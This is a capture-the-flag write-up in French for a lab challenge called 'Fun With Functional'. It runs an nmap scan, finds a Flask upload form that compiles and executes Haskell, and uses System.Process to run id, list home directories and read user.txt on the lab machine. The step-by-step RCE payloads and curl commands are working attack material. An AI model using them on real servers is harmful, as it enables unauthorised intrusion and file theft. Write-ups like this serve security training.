> ![Fun with Functional](/screenshots/fun_with_functional/fun_with_functional.png)

# Challenge Fun With Functional

**Difficulté :** Easy
**Objectif :** récupérer `user.txt`
**Catégorie :** Injection

## Techniques utilisées

- Connexion VPN au lab
- Reconnaissance réseau (scan de ports et de services)
- Énumération d'une application web
- Exécution de code à distance (RCE) via upload de fichier
- Lecture de fichiers sensibles sur le système cible

## Outils utilisés

- OpenVPN
- Exegol (environnement de pentest conteneurisé)
- nmap
- curl
- nano
- GHC (compilateur Haskell, utilisé côté serveur)

## Étapes réalisées

### 1. Connexion au VPN

Connexion au réseau du lab via OpenVPN à l'aide du fichier de
configuration fourni par la plateforme.

```
sudo openvpn --config NOMVPN.ovpn
```

- `sudo` : nécessaire pour créer l'interface réseau virtuelle (tun/tap).
- `--config NOMVPN.ovpn` : fichier de configuration OpenVPN fourni par la plateforme, à remplacer par le nom réel du fichier.

Le terminal est resté ouvert tant que la connexion VPN devait rester active.

### 2. Lancement de l'environnement Exegol

Exegol est un environnement de pentest conteneurisé (basé sur Docker) qui embarque les outils nécessaires (nmap, gobuster, ffuf, etc.).

```
exegol start NOMCHOISI
```

- `NOMCHOISI` : nom donné au conteneur Exegol.

Cette commande ouvre un shell interactif à l'intérieur de l'environnement Exegol, dans lequel toutes les commandes suivantes ont été exécutées.

### 3. Scan réseau (nmap)

```
nmap -sV -sC IP
```

- `-sV` : détection des versions des services actifs sur les ports ouverts.
- `-sC` : exécution des scripts par défaut de nmap (bannières, informations complémentaires).

**Résultat :** deux ports ouverts.
> ![Fun with Functional](/screenshots/fun_with_functional/nmap.png)

| Port | Service | Détail |
|---|---|---|
| 22 | SSH | OpenSSH 10.0p2 Debian |
| 5001 | HTTP | Werkzeug/3.1.8 (Flask), Python/3.13.5 |

La bannière HTTP du port 5001 affiche un message d'accueil mentionnant une page "FUN with functionnal !" et un lien vers `/homework`.

### 4. Découverte du service web
> ![Welcome](/screenshots/fun_with_functional/welcome.png)

Requête sur la page d'accueil :

```
curl -v http://IP:5001
```
> ![Curl IP:PORT](/screenshots/fun_with_functional/first_homework.png)

La page retournée invite à se rendre sur `/homework` pour un premier exercice.

Requête curl sur la page Homework :

```
curl -v http://IP:5001/homework
```
> ![Curl homework](/screenshots/fun_with_functional/send_hs.png)


La page contient un formulaire d'upload de fichier (`multipart/form-data`) demandant l'envoi d'un programme Haskell (extension `.hs`).

> ![Submit your work](/screenshots/fun_with_functional/submit_your_work_here.png)

### 5. Premier envoi d'un fichier Haskell valide

Création d'un fichier Haskell minimal,directement depuis le terminal Exegol :

```
echo 'main = putStrLn "I love Haskell"' > test.hs
cat test.hs
```

- `echo '...' > test.hs` : écrit le contenu indiqué dans le fichier
  `test.hs` (créé s'il n'existe pas, écrasé sinon).
- `cat test.hs` : affiche le contenu du fichier pour vérification avant envoi.

> ![Fichier .hs](/screenshots/fun_with_functional/hs_1.png)

Envoi du fichier au serveur :

```
curl -v -F "file=@test.hs" http://IP:5001/homework
```
> ![Envoi au serveur](/screenshots/fun_with_functional/send_server_1.png)

- `-F "file=@test.hs"` : envoie le fichier `test.hs` en upload
  (`multipart/form-data`) dans le champ `file`, tel qu'attendu par le   formulaire HTML observé précédemment.

Le serveur répond par une redirection (302) vers `/uploads/test.hs`, indiquant que le fichier a été pris en charge côté
serveur.

Récupération du résultat :

```
curl -v http://IP:5001/uploads/test.hs
```

> ![Curl Résultat](/screenshots/fun_with_functional/curl_test_1.png)

Le contenu renvoyé montre que le fichier a été compilé avec GHC puis
exécuté :

```
[1 of 2] Compiling Main ( /var/www/html/uploads/test.hs, ... )
[2 of 2] Linking /var/www/html/uploads/test
I love Haskell
```

- le fichier envoyé est compilé et exécuté côté serveur
- l'arborescence du serveur inclut le chemin `/var/www/html/uploads/`.

### 6. Confirmation de l'exécution de commandes système

Le module `System.Process` permet d'appeler des commandes systèmes depuis un
programme Haskell.

Modification du fichier avec `nano` :

```
nano test.hs
```

Nouveau contenu du fichier :

```haskell
import System.Process

main = do
    output <- readProcess "id" [] ""
    putStrLn output
```
> ![Fichier .hs](/screenshots/fun_with_functional/hs_2.png)

- `import System.Process` : importe le module Haskell permettant d'exécuter des commandes externes.
- `readProcess "id" [] ""` : exécute la commande système `id` (aucun argument, aucune entrée standard) et récupère sa sortie standard sous forme de chaîne de caractères.
- `putStrLn output` : affiche cette sortie, qui sera renvoyée par le serveur dans la réponse HTTP.

Vérification du fichier puis envoi :

```
cat test.hs
curl -v -F "file=@test.hs" http://IP:5001/homework
curl -v http://IP:5001/uploads/test.hs
```

**Résultat obtenu :**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Indique une exécution de commande arbitraire côté serveur, avec les privilèges de l'utilisateur `www-data`. 

### 7. Énumération du répertoire `/home`

Modification du script pour lister le contenu de `/home` :

```
import System.Process

main = do
    output <- readProcess "ls" ["-la", "/home"] ""
    putStrLn output
```
> ![Fichier .hs](/screenshots/fun_with_functional/hs_4.png)

- `readProcess "ls" ["-la", "/home"] ""` : exécute `ls -la /home`, soit un listing détaillé (permissions, propriétaire, fichiers cachés) du répertoire `/home`.

Vérification du fichier puis envoi :

```
cat test.hs
curl -v -F "file=@test.hs" http://IP:5001/homework
curl -v http://IP:5001/uploads/test.hs
```

**Résultat :** 
> ![Prof](/screenshots/fun_with_functional/user_prof.png)
un seul utilisateur présent, `prof`.

```
drwxr-xr-x 1 prof prof 4096 Aug 27 09:44 prof
```

### 8. Énumération du répertoire personnel de `prof`

Modification du script pour cibler `/home/prof` :

```haskell
import System.Process

main = do
    output <- readProcess "ls" ["-la", "/home/prof"] ""
    putStrLn output
```

Vérification du fichier puis envoi :

```
cat test.hs
curl -v -F "file=@test.hs" http://IP:5001/homework
curl -v http://IP:5001/uploads/test.hs
```

**Résultat :** présence d'un fichier `user.txt`, lisible par tous les utilisateurs (permissions `rw-r--r--`), et d'un répertoire `.ssh`.

```
-rw-r--r-- 1 prof prof   37 Jul 23 13:42 user.txt
drwxr-xr-x 1 prof prof 4096 Jul 23 13:42 .ssh
```
> ![Répertoire Prof](/screenshots/fun_with_functional/ls_prof.png)

### 9. Lecture du flag

Modification du script pour lire directement le contenu de `user.txt` :

```haskell
import System.Process

main = do
    output <- readProcess "cat" ["/home/prof/user.txt"] ""
    putStrLn output
```

- `readProcess "cat" ["/home/prof/user.txt"] ""` : exécute `cat /home/prof/user.txt`, ce qui affiche le contenu du fichier
ciblé. 
Les permissions du fichier (lisible par tous) permettent à l'utilisateur `www-data` d'y accéder sans restriction.

```
cat test.hs
curl -v -F "file=@test.hs" http://IP:5001/homework
curl -v http://IP:5001/uploads/test.hs
```

**Résultat :**

```
{EPI-masked-flag}
```
> ![Flag](/screenshots/fun_with_functional/flag_fwf.png)


## Conclusion

Le flag `user.txt` a été obtenu par exploitation d'une exécution de code arbitraire (RCE) via un formulaire d'upload de fichiers Haskell.

Le serveur compile et exécute sans restriction tout code source reçu, ce qui permet d'appeler des commandes système via le module `System.Process`.

[Voir Fun with functional #2](/injection/fun_with_functional_2.md)